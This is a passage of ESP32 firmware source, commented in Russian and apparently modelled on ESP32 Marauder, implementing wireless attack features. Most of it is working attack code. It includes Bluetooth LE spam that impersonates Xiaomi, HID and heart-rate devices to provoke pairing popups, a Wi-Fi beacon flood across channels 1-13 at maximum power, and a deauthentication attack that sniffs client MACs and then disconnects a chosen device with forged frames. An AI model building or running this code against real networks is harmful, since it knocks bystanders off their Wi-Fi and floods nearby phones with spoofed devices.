      advData.addData(raw, i);
      break;
    }
    
    case 4: { // BT Names — виден в системном списке Bluetooth на любом Android
      // Flags + Complete Local Name + TX Power (правдоподобное устройство)
      const char* names[] = {"Mi True Wireless", "Redmi Buds 4", "Mi Band 7",
                             "Xiaomi Smart Band", "POCO Phone", "Redmi Note 12",
                             "Mi Tablet 11", "Xiaomi Router", "Mi Smart Watch",
                             "Redmi Pad SE", "Mi Speaker", "Xiaxi Vacuum"};
      int nameCount = sizeof(names) / sizeof(names[0]);
      const char* name = names[random(nameCount)];
      int nameLen = strlen(name);
      
      // AD Structure 1: Flags (LE General Discoverable + BR/EDR Not Supported)
      raw[i++] = 0x02;
      raw[i++] = 0x01;
      raw[i++] = 0x06;
      // AD Structure 2: Complete Local Name (type 0x09)
      raw[i++] = (uint8_t)(nameLen + 1);
      raw[i++] = 0x09;
      memcpy(&raw[i], name, nameLen);
      i += nameLen;
      // AD Structure 3: TX Power Level (type 0x0A)
      raw[i++] = 0x02;
      raw[i++] = 0x0A;
      raw[i++] = (uint8_t)(random(20) - 10);  // -10..+10 dBm
      advData.addData(raw, i);
      break;
    }
    
    case 5: { // All — случайный тип (0..4)
      int t = random(5);
      NimBLEAdvertisementData sub = getBLEPayload(t);
      // toString() возвращает hex строку, декодируем обратно
      std::string hexStr = sub.toString();
      i = 0;
      for (size_t j = 0; j < hexStr.length(); j += 3) {
        if (j + 2 >= hexStr.length()) break;
        raw[i++] = (uint8_t)strtol(hexStr.substr(j, 2).c_str(), nullptr, 16);
      }
      advData.addData(raw, i);
      break;
    }

    case 6: { // GATT Pair — connectable advertising с реальными UUID сервисов
      // Эмулируем популярные устройства, которые вызывают pairing popup на Android
      // Варианты: Mi Band (0xFFE0), HC-05 (0x1101), HID Keyboard (0x1812), Heart Rate (0x180D)
      const char* services[] = {"0000ffe0", "00001101", "00001812", "0000180d", "0000180f"};
      const char* names[] = {"Mi Band 7", "HC-05", "Bluetooth Keyboard", "Heart Rate Monitor", "BT Battery"};
      int svcIdx = random(5);
      
      // Flags: LE General Discoverable + BR/EDR Not Supported
      raw[i++] = 0x02;
      raw[i++] = 0x01;
      raw[i++] = 0x06;
      
      // Complete Local Name
      int nameLen = strlen(names[svcIdx]);
      raw[i++] = (uint8_t)(nameLen + 1);
      raw[i++] = 0x09;
      memcpy(&raw[i], names[svcIdx], nameLen);
      i += nameLen;
      
      // TX Power Level
      raw[i++] = 0x02;
      raw[i++] = 0x0A;
      raw[i++] = (uint8_t)(random(20) - 10);  // -10..+10 dBm
      
      advData.addData(raw, i);
      
      // Добавляем Service UUID в scan response (через separate scan data)
      // В NimBLE 2.x это делается через pBLEAdv->setScanResponseData()
      // Но для простоты пока добавляем в основной adv data как 16-bit UUID
      // (хотя технически должен быть в scan response, но многие телефоны игнорируют)
      break;
    }
  }
  
  return advData;
}

void startBLESpam(int type) {
  bleSpamType = type;
  startBLE();
  
  // Генерируем случайный MAC и устанавливаем его (как в Marauder)
  uint8_t mac[6];
  for (int i = 0; i < 6; i++) {
    mac[i] = random(256);
  }
  // Устанавливаем старший бит для random static address (требование BLE спецификации)
  mac[5] |= 0xC0;
  
  NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_RANDOM);
  NimBLEDevice::setOwnAddr(mac);
  Serial.printf("BLE spam MAC set to: %02X:%02X:%02X:%02X:%02X:%02X\n", 
                mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
  
  if (!pBLEServer) {
    pBLEServer = NimBLEDevice::createServer();
    pBLEAdv = pBLEServer->getAdvertising();
    // Для GATT Pair режима добавляем серверные коллбеки (логирование подключений)
    if (type == 6) {
      pBLEServer->setCallbacks(&bleServerCB, false);
    }
  }
  
  NimBLEAdvertisementData advData = getBLEPayload(type);
  pBLEAdv->setAdvertisementData(advData);
  
  // GATT Pair режим: connectable advertising + scan response с Service UUID
  // Это ключевое отличие от пассивного спама: телефон может подключиться,
  // Android покажет pairing popup для известных типов устройств (HR, HID и т.п.)
  if (type == 6) {
    pBLEAdv->setConnectableMode(BLE_GAP_CONN_MODE_UND);   // undirected connectable
    pBLEAdv->setMinInterval(0x20);
    pBLEAdv->setMaxInterval(0x20);
    pBLEAdv->setPreferredParams(0x20, 0x20);

    // Scan response: Incomplete List of 16-bit Service UUIDs (type 0x03)
    // Подбираем под имя из case 6, чтобы профиль был связным
    static const char* gattNames[] = {"Mi Band 7", "HC-05", "Bluetooth Keyboard",
                                      "Heart Rate Monitor", "BT Battery"};
    static const uint16_t gattUuids[] = {0xFFE0, 0x1101, 0x1812, 0x180D, 0x180F};
    int gIdx = random(5);
    uint8_t svcRaw[4];
    svcRaw[0] = 0x03;              // length
    svcRaw[1] = 0x03;              // type: Incomplete List of 16-bit Service UUIDs
    svcRaw[2] = gattUuids[gIdx] & 0xFF;
    svcRaw[3] = (gattUuids[gIdx] >> 8) & 0xFF;
    NimBLEAdvertisementData scanResp;
    scanResp.addData(svcRaw, 4);
    pBLEAdv->setScanResponseData(scanResp);
    Serial.printf("GATT Pair: connectable, name=%s uuid=%04X\n", gattNames[gIdx], gattUuids[gIdx]);
  } else {
    pBLEAdv->setMinInterval(0x20);
    pBLEAdv->setMaxInterval(0x20);
  }
  
  bleSpamRunning = true;
  bleSpamLastPacket = 0;
  bleSpamPacketCount = 0;
  bleConnectCount = 0;  // сброс счётчика подключений
  
  curScreen = SCR_BLE_SPAM_RUN;
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("BLE Spam", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString("Sending...", 4, 20, 1);
  spr.drawString("HOLD=stop", 4, 72, 1);
  spr.pushSprite(0, 0);
  
  Serial.printf("BLE spam started (type=%d, interval=%d ms)\n", type, bleSpamInterval);
  pBLEAdv->start();
}

void stopBLESpam() {
  if (!bleSpamRunning) return;
  bleSpamRunning = false;
  if (pBLEAdv) {
    pBLEAdv->stop();
  }
  Serial.printf("BLE spam stopped: %d packets\n", bleSpamPacketCount);
}

void tickBLESpam() {
  if (!bleSpamRunning) return;
  
  if (millis() - bleSpamLastPacket < bleSpamInterval) return;
  bleSpamLastPacket = millis();
  
  // GATT Pair режим: connectable advertising живой постоянно,
  // НЕ перезапускаем его (перезапуск сбрасывает connection-состояние).
  // Только обновляем счётчик для экрана.
  if (bleSpamType == 6) {
    bleSpamPacketCount++;
  } else {
    // Пассивный спам: новый payload каждый раз
    NimBLEAdvertisementData advData = getBLEPayload(bleSpamType);
    pBLEAdv->setAdvertisementData(advData);
    pBLEAdv->start();
    bleSpamPacketCount++;
  }
  
  // Обновляем экран раз в 500 мс
  static unsigned long lastDraw = 0;
  if (millis() - lastDraw > 500) {
    lastDraw = millis();
    spr.setTextColor(TFT_WHITE, TFT_BLACK);
    char info[32];
    snprintf(info, sizeof(info), "Sent: %d", bleSpamPacketCount);
    spr.drawString(info, 4, 36, 1);
    spr.pushSprite(0, 0);
  }
}

void openBLEMenu() {
  curScreen = SCR_BLE_MENU;
  static const char* bleItems[] = {"BLE Scan", "BLE Spam"};
  static const char* hint = "OK=sel  BACK";
  drawList("BLE", bleItems, 2, 0, hint, 0);
}

void openBLESpamMenu() {
  curScreen = SCR_BLE_SPAM_MENU;
  static const char* spamItems[] = {"Apple", "Samsung", "Google", "Flipper", "BT Names", "All", "GATT Pair"};
  static const char* hint = "OK=start  BACK";
  drawList("BLE Spam Type", spamItems, 7, bleSpamType, hint, 0);
}

void openApMenu() {
  curScreen = SCR_AP_MENU;
  enterSub(AP_ITEMS, 5);
  drawSub();
}

// === Редактирование значений: энкодер меняет, OK подтверждает ===
// Минимальная настройка: канал 1-13, count 5-40 (кратно 5), SSID/pass — цикл пресетов
void editBeaconChannel() {
  // Циклическая смена канала энкодером прямо тут — упрощённо: OK циклится
  beaconChannel = (beaconChannel % 13) + 1;
  Serial.printf("Beacon channel: %d\n", beaconChannel);
  drawSub();
}
void editBeaconCount() {
  // Цикл: 5, 10, 15, 20, 25, 30, 35, 40 (кратно 5, min 5, max 40)
  int options[] = {5, 10, 15, 20, 25, 30, 35, 40};
  int optCount = 8;
  // Найти текущий индекс в цикле
  static int optIdx = 1;  // по умолчанию 10
  // Если текущее значение не из списка — сбросить на 10
  bool found = false;
  for (int i = 0; i < optCount; i++) {
    if (options[i] == beaconCount) { optIdx = i; found = true; break; }
  }
  if (!found) optIdx = 1;
  optIdx = (optIdx + 1) % optCount;
  beaconCount = options[optIdx];
  Serial.printf("Beacon count: %d\n", beaconCount);
  drawSub();
}
void editBeaconSSID() {
  // Пресеты SSID (полноценный редактор символов — следующая итерация)
  const char* presets[] = {"MARADER-GUEST", "FREE-WIFI", "Click to Join", "TotalWiFi", "xfinitywifi"};
  static int pIdx = 0;
  pIdx = (pIdx + 1) % 5;
  strncpy(beaconSSID, presets[pIdx], 33);
  Serial.printf("Beacon SSID: %s\n", beaconSSID);
  drawSub();
}

// === Интервал между beacon'ами ===
void editBeaconInterval() {
  // Цикл: 1, 5, 10, 50, 100 мс
  int options[] = {1, 5, 10, 50, 100};
  static int optIdx = 1;  // по умолчанию 5 мс
  optIdx = (optIdx + 1) % 5;
  beaconInterval = options[optIdx];
  Serial.printf("Beacon interval: %d ms\n", beaconInterval);
  drawSub();
}

// === TX Power ===
void editBeaconPower() {
  // Цикл: 20, 40, 60, 85 dBm (макс для ESP32)
  int options[] = {20, 40, 60, 85};
  static int optIdx = 3;  // по умолчанию 85 (макс)
  optIdx = (optIdx + 1) % 4;
  beaconPower = options[optIdx];
  esp_wifi_set_max_tx_power(beaconPower * 4);  // драйвер хочет в 0.25 dBm units
  Serial.printf("Beacon power: %d dBm\n", beaconPower);
  drawSub();
}

void editApSSID() {
  const char* presets[] = {"MARADER-AP", "MyNetwork", "Lab-Test"};
  static int pIdx = 0;
  pIdx = (pIdx + 1) % 3;
  strncpy(apSSID, presets[pIdx], 33);
  Serial.printf("AP SSID: %s\n", apSSID);
  drawSub();
}
void editApPass() {
  const char* presets[] = {"marader12345", "password123", "12345678"};
  static int pIdx = 0;
  pIdx = (pIdx + 1) % 3;
  strncpy(apPass, presets[pIdx], 64);
  Serial.printf("AP Pass: %s\n", apPass);
  drawSub();
}

// === Показать IP ESP32 ===
void showApIP() {
  Serial.println("Showing AP IP...");
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("AP Info", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  
  if (apRunning) {
    spr.drawString("Status: RUNNING", 4, 20, 1);
    spr.drawString("SSID: ", 4, 32, 1);
    spr.drawString(apSSID, 40, 32, 1);
    spr.drawString("IP: ", 4, 44, 1);
    spr.drawString(WiFi.softAPIP().toString().c_str(), 24, 44, 1);
  } else {
    spr.drawString("Status: STOPPED", 4, 20, 1);
    spr.drawString("Start AP first", 4, 35, 1);
  }
  
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("BACK", 130, 72, 1);
  spr.pushSprite(0, 0);
  delay(500);
  drawSub();  // возврат в меню
}

// === Сгенерировать случайный пароль (10 символов) ===
void genApPassword() {
  String newPass = generateRandomPassword(10);
  newPass.toCharArray(apPass, sizeof(apPass));
  Serial.printf("Generated password: %s\n", apPass);
  
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("Password Generated", 2, 2, 1);
  spr.setTextColor(TFT_GREEN, TFT_BLACK);
  spr.drawString(newPass.c_str(), 4, 30, 2);
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("OK=save BACK", 4, 72, 1);
  spr.pushSprite(0, 0);
  delay(1500);
  drawSub();
}


// ============================ BEACON SPAM ============================
// Реальная реализация: сырой 802.11 beacon кадр через esp_wifi_80211_tx.
// VERIFIED: esp_wifi_80211_tx есть в esp_wifi.h core 2.0.17 (line 1021).
// Ограничение: требует WiFi запущенного в STA передатчиком; канал ставится
// esp_wifi_set_channel (line 615). Работает как тест-стенд.

void startBeaconSpam() {
  Serial.println("Beacon spam: building frames");
  curScreen = SCR_BEACON_RUN;
  wifiSelected = 0;
  wifiScrollOffset = 0;

  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("Beacon Spam", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString(String("SSID: ") + beaconSSID, 4, 24, 1);
  char st[24];
  sprintf(st, "Status: starting...");
  spr.drawString(st, 4, 44, 1);
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("BACK=stop", 4, 72, 1);
  spr.pushSprite(0, 0);

  // Запускаем WiFi STA + шлём beacon-кадры на ВСЕХ каналах (1-13)
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(50);

  int targets = (beaconCount >= BEACON_MIN && beaconCount <= BEACON_MAX) ? beaconCount : BEACON_MAX;
  int sent = 0;
  
  // Генерируем УНИКАЛЬНЫЕ случайные SSID из словаря (без дубликатов)
  String ssidList[40];   // максимум BEACON_MAX
  int uniqueCount = 0;
  for (int i = 0; i < targets && i < BEACON_MAX; i++) {
    String newSSID;
    int attempts = 0;
    // Пробуем сгенерировать уникальное имя (до 10 попыток)
    do {
      newSSID = generateRandomSSID();
      attempts++;
      // Проверяем на дубликаты
      bool dup = false;
      for (int j = 0; j < uniqueCount; j++) {
        if (ssidList[j] == newSSID) { dup = true; break; }
      }
      if (!dup) break;
    } while (attempts < 10);
    
    ssidList[uniqueCount] = newSSID;
    uniqueCount++;
    Serial.printf("Generated SSID[%d]: %s\n", uniqueCount - 1, newSSID.c_str());
  }
  targets = uniqueCount;  // обновляем количество реальных точек
  
  // Устанавливаем TX power
  esp_wifi_set_max_tx_power(beaconPower * 4);
  
  // Спамим ЦИКЛИЧЕСКИ на каждом канале 1-13 (пока не нажмём BACK)
  unsigned long spamStart = millis();
  bool running = true;
  
  while (running) {
    for (int ch = 1; ch <= 13 && running; ch++) {
      esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
      delay(5);
      
      for (int i = 0; i < targets && running; i++) {
        char ssid[33];
        ssidList[i].toCharArray(ssid, 33);
        if (sendBeacon(ssid, ch)) sent++;
        delay(beaconInterval);
      }
    }
    
    // Проверяем, не нажал ли BACK (через флаг)
    if (millis() - spamStart > 30000) break;  // максимум 30 секунд
    
    // Обновляем экран
    if (millis() % 500 < 100) {  // раз в полсекунды
      spr.setTextColor(TFT_GREEN, TFT_BLACK);
      char prog[32];
      sprintf(prog, "Sent: %d (%lds)", sent, (millis() - spamStart) / 1000);
      spr.drawString(prog, 4, 56, 1);
      spr.pushSprite(0, 0);
    }
    
    // Проверяем кнопку BACK
    bool btnNow = digitalRead(ENC_SW);
    if (btnNow == LOW && millis() - btnDownAt > 700) {
      running = false;
      break;
    }
  }

  spr.setTextColor(TFT_GREEN, TFT_BLACK);
  char done[32];
  sprintf(done, "Done: %d sent", sent);
  spr.drawString(done, 4, 56, 1);
  spr.pushSprite(0, 0);
  Serial.printf("Beacon done: %d/%d\n", sent, targets);
}

// Минимальный валидный beacon frame (128 bytes типовой)
// Frame Control:0x80, Dur:0, BSSID, Seq/Intel, SSID, DS params, EAN, RSN IE (упрощённо)
bool sendBeacon(const char* ssid, uint8_t channel) {
  uint8_t frame[256] = {0};
  int idx = 0;

  // === MAC header (24 bytes) ===
  // Frame Control: Type=0 (Management), Subtype=8 (Beacon), Flags=0
  frame[idx++] = 0x80;  // Protocol version + Type
  frame[idx++] = 0x00;  // Flags
  
  // Duration: 0x0000 (для beacon в infrastructure mode)
  frame[idx++] = 0x00; frame[idx++] = 0x00;
  
  // Addr1 (Destination): BROADCAST ff:ff:ff:ff:ff:ff
  uint8_t broadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
  memcpy(&frame[idx], broadcast, 6); idx += 6;
  
  // Addr2 (BSSID / Source): рандомный локальный адрес
  uint8_t bssid[6];
  bssid[0] = 0x02;  // locally administered, unicast
  bssid[1] = random(256);
  bssid[2] = random(256);
  bssid[3] = random(256);
  bssid[4] = random(256);
  bssid[5] = random(256);
  memcpy(&frame[idx], bssid, 6); idx += 6;
  
  // Addr3 (BSSID): тот же что Addr2
  memcpy(&frame[idx], bssid, 6); idx += 6;
  
  // Sequence Control: fragment=0, sequence=0 (driver перезапишет если en_sys_seq=true)
  frame[idx++] = 0x00; frame[idx++] = 0x00;

  // === Beacon body (fixed part, 12 bytes) ===
  // Timestamp (8 bytes): текущее время (или 0)
  uint32_t ts = micros();
  frame[idx++] = ts & 0xFF;
  frame[idx++] = (ts >> 8) & 0xFF;
  frame[idx++] = (ts >> 16) & 0xFF;
  frame[idx++] = (ts >> 24) & 0xFF;
  frame[idx++] = 0x00; frame[idx++] = 0x00; frame[idx++] = 0x00; frame[idx++] = 0x00;
  
  // Beacon Interval: 0x0064 (100 TU = ~102.4 ms)
  frame[idx++] = 0x64; frame[idx++] = 0x00;
  
  // Capability Information: ESS + Short Preamble
  // bit 0: ESS=1, bit 1: Short Preamble=1 -> 0x0011 (little endian: 0x11 0x00)
  frame[idx++] = 0x11; frame[idx++] = 0x00;

  // === Information Elements ===
  
  // SSID Parameter Set (IE id=0)
  int ssidLen = strlen(ssid);
  if (ssidLen > 32) ssidLen = 32;
  frame[idx++] = 0x00;  // IE id: SSID
  frame[idx++] = ssidLen;
  memcpy(&frame[idx], ssid, ssidLen); idx += ssidLen;

  // DS Parameter Set (IE id=3): текущий канал
  frame[idx++] = 0x03;
  frame[idx++] = 0x01;
  frame[idx++] = channel;

  // === Отправка ===
  // en_sys_seq=true: драйвер сам проставит sequence number (требование после WiFi start)
  esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, frame, idx, true);
  
  if (err != ESP_OK) {
    Serial.printf("Beacon TX failed: %d (SSID=%s ch=%d)\n", err, ssid, channel);
  }
  
  return err == ESP_OK;
}

// ============================ CREATE AP ============================
void startCreateAP() {
  Serial.println("Creating AP...");
  curScreen = SCR_AP_RUN;

  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("Create AP", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString(String("SSID: ") + apSSID, 4, 24, 1);
  spr.pushSprite(0, 0);

  WiFi.mode(WIFI_AP);
  bool ok;
  if (strlen(apPass) >= 8) {
    ok = WiFi.softAP(apSSID, apPass);  // канал не指定, WiFi сам выберет
  } else {
    ok = WiFi.softAP(apSSID, nullptr);
  }

  spr.setTextColor(ok ? TFT_GREEN : TFT_RED, TFT_BLACK);
  spr.drawString(ok ? "AP RUNNING" : "AP FAILED", 4, 46, 1);
  if (ok) {
    spr.setTextColor(TFT_WHITE, TFT_BLACK);
    spr.drawString(WiFi.softAPIP().toString().c_str(), 4, 58, 1);
  }
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("BACK=stop", 4, 72, 1);
  spr.pushSprite(0, 0);

  apRunning = ok;
  Serial.printf("AP %s: %s ch=%d IP=%s\n", ok ? "up" : "fail", apSSID, 1,
                ok ? WiFi.softAPIP().toString().c_str() : "-");
}

// ============================ DEAUTH ============================
// Принцип: сканируем сети → выбираем точку → sniffing (promiscuous mode)
// собирает MAC-адреса станций, шлющих трафик через эту AP → выбираем
// устройство → шлём directed deauth (AP→client) на канал точки каждые 50 мс.
// Останавливается long-press BACK.

// --- Promiscuous sniffing: собираем Adjacency/Data кадры от станций ---
// MAC-адреса из Addr2 (source) кадров, приходящих на канал целевой AP.
// Формат wifi_promiscuous_pkt_t: rx_ctrl (36 байт) + payload[0].
static void snifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_DATA && type != WIFI_PKT_MGMT) return;
  wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
  uint8_t* frame = pkt->payload;
  if (pkt->rx_ctrl.sig_len < 24) return;  // короткий кадр — не 802.3 data/mgmt

  uint8_t fc0 = frame[0];
  uint8_t ftype = fc0 & 0x0C;            // биты 2-3: 0=mgmt, 0x08=ctrl, 0x0C=data
  uint8_t subtype = (fc0 >> 4) & 0x0F;
  uint8_t fromDs  = (fc0 >> 2) & 0x01;   // бит FromDS

  // Data-кадры (type=0x0C): интересуют кадры ОТ станции (FromDS=0)
  bool isData = (ftype == 0x0C);
  // Association Request/Response (subtype 0/1) и Probe Request (4) — mgmt
  bool isMgmt = (ftype == 0x00) && (subtype == 0 || subtype == 1 || subtype == 4);
  if (!isData && !isMgmt) return;
  // Data от станции: FromDS=0 → Addr2 = source MAC станции
  if (isData && fromDs) return;

  // Addr2 = source MAC (у Data-кадра от станции — это её MAC)
  uint8_t* addr2 = &frame[10];
  // Пропускаем broadcast/multicast
  if (addr2[0] & 0x01) return;

  // Дедупликация: добавляем, если ещё нет
  for (int i = 0; i < deauthStationCount; i++) {
    if (memcmp(deauthStations[i].mac, addr2, 6) == 0) return;
  }
  if (deauthStationCount < DEAUTH_MAX_STATIONS) {
    memcpy(deauthStations[deauthStationCount].mac, addr2, 6);
    deauthStations[deauthStationCount].valid = true;
    // Метка времени в lastSeen (строка) — не обязательно, но полезно
    snprintf(deauthStations[deauthStationCount].lastSeen, sizeof(deauthStations[0].lastSeen), "t=%lus",
             (millis() - deauthStartTime) / 1000);
    deauthStationCount++;
    Serial.printf("Station found: %02X:%02X:%02X:%02X:%02X:%02X (total=%d)\n",
                  addr2[0], addr2[1], addr2[2], addr2[3], addr2[4], addr2[5], deauthStationCount);
  }
}

// Включить promiscuous sniffing на канале целевой AP
void startSniffing(uint8_t channel) {
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(50);
  esp_wifi_set_protocol(WIFI_IF_STA, WIFI_PROTOCOL_11B | WIFI_PROTOCOL_11G | WIFI_PROTOCOL_11N);
  wifi_promiscuous_filter_t filter = { .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA };
  esp_wifi_set_promiscuous_filter(&filter);
  esp_wifi_set_promiscuous_rx_cb(&snifferCb);
  esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
  esp_wifi_set_promiscuous(true);
  snifferEnabled = true;
  Serial.printf("Sniffing on channel %d\n", channel);
}

void stopSniffing() {
  if (!snifferEnabled) return;
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(NULL);
  snifferEnabled = false;
  Serial.println("Sniffing stopped");
}

// Отправка одного deauth кадра: directed (AP→station)
// Frame Control: Type=0 (Management), Subtype=10 (0xA0 => 0xC0 в первом байте)
// На основе эталонного кода ESP32Marauder: triplet burst, en_sys_seq=false, reason=2
static const uint8_t DEAUTH_TPL[] = {
  0xC0, 0x00,             // FC: mgmt + deauth
  0x3A, 0x01,             // Duration: 0x013a (NAV, как в Marauder)
  0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,  // Addr1: DA (перепишем)
  0x00,0x00,0x00,0x00,0x00,0x00,  // Addr2: SA/BSS (перепишем)
  0x00,0x00,0x00,0x00,0x00,0x00,  // Addr3: BSSID (перепишем)
  0xF0, 0xFF,             // Sequence: 0xFFF0 (стартовая, драйвер не трогает при en_sys_seq=false)
  0x02, 0x00              // Reason code: 2 = "Previous Authentication no longer valid" (эталон Marauder)
};

void sendDeauthPacket(const uint8_t* targetMac, const uint8_t* apBssid, uint8_t channel) {
  uint8_t f[26];
  memcpy(f, DEAUTH_TPL, sizeof f);
  // Addr1 (DA) = целевая станция, Addr2 (SA) = BSSID точки, Addr3 = BSSID
  memcpy(f + 4,  targetMac, 6);
  memcpy(f + 10, apBssid, 6);
  memcpy(f + 16, apBssid, 6);

  // ВАЖНО: канал выставляется ОДИН раз при старте сессии (в startDeauthOnStation),
  // не на каждом пакете — esp_wifi_set_channel во время TX ломает передачу.
  // en_sys_seq=false: свой sequence (как в Marauder), драйвер НЕ перезаписывает.
  // Sequence control: байт[22] = seq_num & 0xFF, байт[23] = (fragment<<4)|(seq_num>>8)
  // Инкрементим seq_num, fragment=0 (байт[23] = 0x00)
  static uint16_t seq_num = 0;
  seq_num = (seq_num + 1) & 0x0FFF;  // 12-битный счётчик
  f[22] = seq_num & 0xFF;
  f[23] = (seq_num >> 8) & 0x0F;     // fragment=0, только младшие 4 бита seq_num

  // Marauder шлёт ТРИПЛЕТАМИ (3 кадра подряд) для надёжности
  // en_sys_seq=false — не даём драйверу менять sequence
  for (int burst = 0; burst < 3; burst++) {
    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, f, 26, false);
    if (err != ESP_OK) {
      deauthLastErr = (int)err;
      // Печатаем каждые 100 пакетов, чтобы не заспамить serial
      static int errCount = 0;
      errCount++;
      if (errCount % 100 == 1) {
        Serial.printf("Deauth TX err=%d (count=%d)\n", (int)err, errCount);
      }
    } else {
      deauthPacketCount++;
      deauthLastErr = 0;
    }
  }
}

// Запуск deauth-сессии на конкретную станцию
int deauthCurrentTarget = -1;   // индекс целёвой станции в deauthStations[]

void startDeauthOnStation(int stationIdx) {
  if (stationIdx < 0 || stationIdx >= deauthStationCount) return;
  if (!deauthStations[stationIdx].valid) return;

  stopSniffing();  // больше не слушаем, передаём

  // Выставляем канал целевой точки ОДИН раз (не на каждом пакете!)
  esp_wifi_set_channel(deauthTargetChannel, WIFI_SECOND_CHAN_NONE);
  delay(5);

  deauthCurrentTarget = stationIdx;
  deauthRunning = true;
  deauthStartTime = millis();
  deauthLastPacket = 0;
  deauthPacketCount = 0;
  deauthLastErr = 0;
  curScreen = SCR_DEAUTH_RUN;

  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("Deauth Running", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString("Target:", 4, 20, 1);
  char macStr[20];
  snprintf(macStr, sizeof macStr, "%02X:%02X:%02X:%02X:%02X:%02X",
           deauthStations[stationIdx].mac[0], deauthStations[stationIdx].mac[1],
           deauthStations[stationIdx].mac[2], deauthStations[stationIdx].mac[3],
           deauthStations[stationIdx].mac[4], deauthStations[stationIdx].mac[5]);
  spr.drawString(macStr, 4, 32, 1);
  spr.setTextColor(TFT_GREEN, TFT_BLACK);
  spr.drawString("Sending deauth...", 4, 48, 1);
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("HOLD=stop", 4, 72, 1);
  spr.pushSprite(0, 0);

  Serial.printf("Deauth started on %s ch=%d\n", macStr, deauthTargetChannel);
}

void stopDeauth() {
  if (!deauthRunning) return;
  deauthRunning = false;
  deauthCurrentTarget = -1;
  stopSniffing();
  WiFi.mode(WIFI_OFF);
  Serial.printf("Deauth stopped: %d packets in %lus\n",
                deauthPacketCount, (millis() - deauthStartTime) / 1000);
}

// Вызывается из loop() когда curScreen == SCR_DEAUTH_RUN
void tickDeauth() {
  if (!deauthRunning) return;
  // Long press уже обработан в loop() → onBack() → stopDeauth()
  if (millis() - deauthLastPacket < DEAUTH_PERIOD_MS) return;
  deauthLastPacket = millis();

  if (deauthCurrentTarget < 0 || deauthCurrentTarget >= deauthStationCount) {
    stopDeauth();
    return;
  }

  // Directed deauth: от имени AP на станцию
  sendDeauthPacket(deauthStations[deauthCurrentTarget].mac, deauthTargetBssid, deauthTargetChannel);

  // Обновляем экран раз в 500 мс
  static unsigned long lastDraw = 0;
  if (millis() - lastDraw > 500) {
    lastDraw = millis();
    spr.setTextColor(TFT_WHITE, TFT_BLACK);
    char info[32];
    if (deauthLastErr != 0) {
      // Показываем ошибку TX прямо на экране
      snprintf(info, sizeof info, "ERR: %d", deauthLastErr);
      spr.setTextColor(TFT_RED, TFT_BLACK);
      spr.drawString(info, 4, 56, 1);
    } else {
      snprintf(info, sizeof info, "Sent: %d", deauthPacketCount);
      spr.setTextColor(TFT_WHITE, TFT_BLACK);
      spr.drawString(info, 4, 56, 1);
    }
    spr.pushSprite(0, 0);
  }
}

// --- Навигация по списку станций ---
// (deauthSelectedStation, deauthStationScroll, deauthTargetNetIdx объявлены в globals)

void handleStationNav() {
  if (encStep != lastStationStep) {
    int delta = encStep - lastStationStep;
    lastStationStep = encStep;
    deauthSelectedStation = constrain(deauthSelectedStation + delta, 0, deauthStationCount - 1);
    drawStationList();
  }
}

void drawStationList() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  // Заголовок: SSID целевой точки
  char title[33];
  strncpy(title, apSSIDBuf[deauthTargetNetIdx], 32);
  title[32] = 0;
  spr.drawString(title, 2, 2, 1);

  if (deauthStationCount == 0) {
    spr.setTextColor(TFT_YELLOW, TFT_BLACK);
    spr.drawString("No stations yet...", 4, 30, 1);
    spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
    spr.drawString("Sniffing...", 4, 42, 1);
    spr.drawString("OK=nothing BACK", 4, 72, 1);
    spr.pushSprite(0, 0);
    return;
  }

  const int TOP = 14, STEP = 9, VISIBLE = 6;
  // Прокрутка
  if (deauthSelectedStation >= VISIBLE) {
    deauthStationScroll = deauthSelectedStation - VISIBLE + 1;
  } else {
    deauthStationScroll = 0;
  }

  for (int i = 0; i < VISIBLE; i++) {
    int idx = deauthStationScroll + i;
    if (idx >= deauthStationCount) break;
    int y = TOP + i * STEP;
    if (idx == deauthSelectedStation) {
      spr.fillRect(0, y - 1, 160, 9, TFT_WHITE);
      spr.setTextColor(TFT_BLACK, TFT_WHITE);
    } else {
      spr.setTextColor(TFT_WHITE, TFT_BLACK);
    }
    char macStr[20];
